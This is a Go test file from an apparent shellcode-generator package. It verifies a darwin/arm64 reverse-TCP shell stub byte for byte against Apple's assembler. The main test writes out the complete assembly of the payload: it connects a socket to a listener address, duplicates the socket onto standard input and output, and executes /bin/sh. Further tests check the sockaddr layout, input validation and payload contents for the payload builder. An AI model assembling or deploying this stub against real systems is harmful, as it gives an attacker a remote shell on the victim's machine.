package scgen

// KNOWN-ANSWER TESTS FOR THE REVERSE-TCP STUB, against Apple's assembler.
//
// Checking an encoder against its own field tables proves nothing: both sides
// would be wrong in the same way. So the expected bytes come from `as`, the
// system assembler, fed the equivalent source. If this package and clang's
// assembler disagree about a single instruction, that is the bug.
//
// GATED on darwin/arm64 with a usable toolchain, and it SKIPS with a reason
// everywhere else rather than passing quietly.

import (
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

// asAssemble runs the system assembler over src and returns the __text bytes.
func asAssemble(t *testing.T, src string) []byte {
	t.Helper()
	if runtime.GOOS != "darwin" || runtime.GOARCH != "arm64" {
		t.Skip("needs Apple's assembler on darwin/arm64 to produce the reference bytes")
	}
	if _, err := exec.LookPath("as"); err != nil {
		t.Skip("no `as` on this host; the reference bytes cannot be produced")
	}
	dir := t.TempDir()
	sPath := filepath.Join(dir, "ref.s")
	oPath := filepath.Join(dir, "ref.o")
	if err := os.WriteFile(sPath, []byte(src), 0o600); err != nil {
		t.Fatal(err)
	}
	out, err := exec.Command("as", "-arch", "arm64", "-o", oPath, sPath).CombinedOutput()
	if err != nil {
		t.Fatalf("as failed: %v\n%s", err, out)
	}
	// otool -t prints 32-BIT WORDS, not bytes — each must be byte-swapped
	// before being used as raw little-endian instruction bytes. Reading them
	// as bytes directly is a trap that produces plausible-looking garbage.
	//
	// -X suppresses the filename and "(__TEXT,__text) section" header lines, so
	// every remaining line is "<address> <word> <word> …" with the address
	// carrying NO trailing colon. My first parser required one and silently
	// matched nothing, which failed as "otool produced no words" rather than as
	// a wrong encoding — a parser bug wearing an encoder bug's clothes.
	dump, err := exec.Command("otool", "-t", "-X", oPath).CombinedOutput()
	if err != nil {
		t.Fatalf("otool failed: %v\n%s", err, dump)
	}
	var words []uint32
	for _, line := range strings.Split(string(dump), "\n") {
		fields := strings.Fields(line)
		if len(fields) < 2 {
			continue
		}
		// fields[0] is the address; the rest are instruction words.
		for _, f := range fields[1:] {
			if len(f) != 8 {
				continue
			}
			var w uint32
			if _, err := fmt.Sscanf(f, "%08x", &w); err != nil {
				continue
			}
			words = append(words, w)
		}
	}
	if len(words) == 0 {
		t.Fatalf("otool produced no words:\n%s", dump)
	}
	b := make([]byte, 0, len(words)*4)
	for _, w := range words {
		var tmp [4]byte
		binary.LittleEndian.PutUint32(tmp[:], w)
		b = append(b, tmp[:]...)
	}
	return b
}

// The one instruction this stub needed that no other stub here uses.
//
// MOV Xd, Xm does not exist as its own AArch64 instruction — it is an alias for
// ORR Xd, XZR, Xm. An encoder that got this wrong would still produce something
// that disassembles, which is exactly why it is checked against `as`.
func TestMovRegRegMatchesApplesAssembler(t *testing.T) {
	cases := []struct{ rd, rm int }{
		{19, 0}, // mov x19, x0 — park the socket fd
		{0, 19}, // mov x0, x19 — hand it back for dup2
		{1, 2},
		{29, 30},
	}
	var src strings.Builder
	src.WriteString(".text\n")
	for _, c := range cases {
		fmt.Fprintf(&src, "mov x%d, x%d\n", c.rd, c.rm)
	}
	want := asAssemble(t, src.String())

	var got []byte
	for _, c := range cases {
		got = emit(got, movRegReg(c.rd, c.rm))
	}
	if len(want) < len(got) {
		t.Fatalf("reference is shorter than the encoding under test: %d vs %d", len(want), len(got))
	}
	for i := 0; i < len(got); i += 4 {
		g := binary.LittleEndian.Uint32(got[i:])
		w := binary.LittleEndian.Uint32(want[i:])
		if g != w {
			c := cases[i/4]
			t.Errorf("mov x%d, x%d: this package encodes %08x, Apple's assembler %08x",
				c.rd, c.rm, g, w)
		}
	}
}

// The whole stub, instruction for instruction, against `as`.
//
// The data (sockaddr_in and the path) is NOT compared — it is not code, and the
// assembler would need directives to emit it identically. What is compared is
// every instruction including both ADR displacements, which are the part most
// likely to be wrong and the part whose failure executes a sockaddr.
func TestDarwinARM64ReverseTCPMatchesApplesAssembler(t *testing.T) {
	const host, port = "127.0.0.1", 4444
	res, err := darwinARM64ReverseTCP(host, port)
	if err != nil {
		t.Fatal(err)
	}
	codeLen := dRevInsCount * 4
	offSA := codeLen
	offPath := offSA + 16

	// The same program as source. The ADR displacements are written as absolute
	// offsets from the start via a label, which is how an assembler expresses
	// what this package computes by hand — so a disagreement is a real one.
	src := fmt.Sprintf(`.text
_start:
    mov  x0, #2
    mov  x1, #1
    mov  x2, #0
    mov  x16, #%d
    svc  #0x80
    mov  x19, x0
    adr  x1, Lsa
    mov  x2, #16
    mov  x16, #%d
    svc  #0x80
    cbnz x0, Lfail
    mov  x0, x19
    mov  x1, #0
    mov  x16, #%d
    svc  #0x80
    mov  x0, x19
    mov  x1, #1
    mov  x16, #%d
    svc  #0x80
    mov  x0, x19
    mov  x1, #2
    mov  x16, #%d
    svc  #0x80
    adr  x0, Lpath
    sub  sp, sp, #16
    stp  x0, xzr, [sp]
    mov  x1, sp
    mov  x2, #0
    mov  x16, #%d
    svc  #0x80
Lfail:
    mov  x0, #1
    mov  x16, #%d
    svc  #0x80
Lsa:
    .space %d
Lpath:
    .asciz "/bin/sh"
`, darwinSysSocket, darwinSysConnect,
		darwinSysDup2, darwinSysDup2, darwinSysDup2,
		darwinSysExecve, darwinSysExit, offPath-offSA)

	want := asAssemble(t, src)
	got := res.Code

	if len(want) < codeLen {
		t.Fatalf("the assembler produced %d bytes, fewer than the %d bytes of code under test",
			len(want), codeLen)
	}
	mismatch := 0
	for i := 0; i < codeLen; i += 4 {
		g := binary.LittleEndian.Uint32(got[i:])
		w := binary.LittleEndian.Uint32(want[i:])
		if g != w {
			mismatch++
			note := ""
			switch i / 4 {
			case dRevIdxADRSockaddr:
				note = "  ← the ADR for the sockaddr; a wrong displacement here connects nowhere"
			case dRevIdxADRPath:
				note = "  ← the ADR for \"/bin/sh\"; a wrong displacement here executes data"
			case dRevIdxCBNZ:
				note = "  ← the CBNZ checking connect(); wrong here means a shell on a dead socket"
			}
			t.Errorf("instruction %d (offset %d): scgen %08x, Apple's assembler %08x%s",
				i/4, i, g, w, note)
		}
	}
	if mismatch == 0 {
		t.Logf("all %d instructions match Apple's assembler", codeLen/4)
	}
}

// The sockaddr_in must be right in the only way that matters: byte for byte,
// with the platform difference in the first two bytes.
func TestSockaddrInLayout(t *testing.T) {
	d, err := sockaddrIn(true, "10.1.10.22", 4444)
	if err != nil {
		t.Fatal(err)
	}
	l, err := sockaddrIn(false, "10.1.10.22", 4444)
	if err != nil {
		t.Fatal(err)
	}

	// darwin: sin_len = 16, sin_family = 2.  linux: sin_family = 2 as u16 LE.
	if d[0] != 16 || d[1] != 2 {
		t.Errorf("darwin sockaddr starts %02x %02x, want 10 02 (sin_len, AF_INET)", d[0], d[1])
	}
	if l[0] != 2 || l[1] != 0 {
		t.Errorf("linux sockaddr starts %02x %02x, want 02 00 (AF_INET as u16 LE)", l[0], l[1])
	}
	// Port and address in NETWORK order on both.
	for name, sa := range map[string][]byte{"darwin": d, "linux": l} {
		if got := binary.BigEndian.Uint16(sa[2:4]); got != 4444 {
			t.Errorf("%s: port reads %d big-endian, want 4444", name, got)
		}
		if want := []byte{10, 1, 10, 22}; string(sa[4:8]) != string(want) {
			t.Errorf("%s: address is % x, want % x", name, sa[4:8], want)
		}
		for i := 8; i < 16; i++ {
			if sa[i] != 0 {
				t.Errorf("%s: sin_zero[%d] is %02x, want 00", name, i-8, sa[i])
			}
		}
		if len(sa) != 16 {
			t.Errorf("%s: sockaddr is %d bytes, want 16", name, len(sa))
		}
	}
}

// A hostname must be REFUSED, not resolved. Resolving here would bake this
// machine's DNS answer into the payload without telling the operator.
func TestReverseTCPRefusesWhatItCannotHonestlyEmbed(t *testing.T) {
	for _, tc := range []struct{ host, why string }{
		{"example.com", "a hostname"},
		{"", "an empty host"},
		{"::1", "an IPv6 address"},
		{"2001:db8::1", "an IPv6 address"},
	} {
		if _, err := darwinARM64ReverseTCP(tc.host, 4444); err == nil {
			t.Errorf("%s (%s) was accepted; the stub has no resolver and builds AF_INET only",
				tc.host, tc.why)
		}
	}
	for _, port := range []int{0, -1, 65536, 99999} {
		if _, err := darwinARM64ReverseTCP("127.0.0.1", port); err == nil {
			t.Errorf("port %d was accepted", port)
		}
	}
}

// The listener address is recoverable from the artefact, and the rest-gaps must
// say so — it is the difference between a payload and an infrastructure leak.
func TestReverseTCPAdmitsTheAddressIsInTheBytes(t *testing.T) {
	res, err := darwinARM64ReverseTCP("203.0.113.7", 31337)
	if err != nil {
		t.Fatal(err)
	}
	// It really is in there, in network order.
	if !strings.Contains(string(res.Code), string([]byte{203, 0, 113, 7})) {
		t.Error("the address is not in the payload at all, which contradicts the listing")
	}
	joined := strings.ToLower(strings.Join(res.RestGaps, " "))
	for _, want := range []string{
		"listener address is in the bytes",
		"no retry",
		"cleartext",
	} {
		if !strings.Contains(joined, want) {
			t.Errorf("the rest-gaps do not mention %q", want)
		}
	}
}
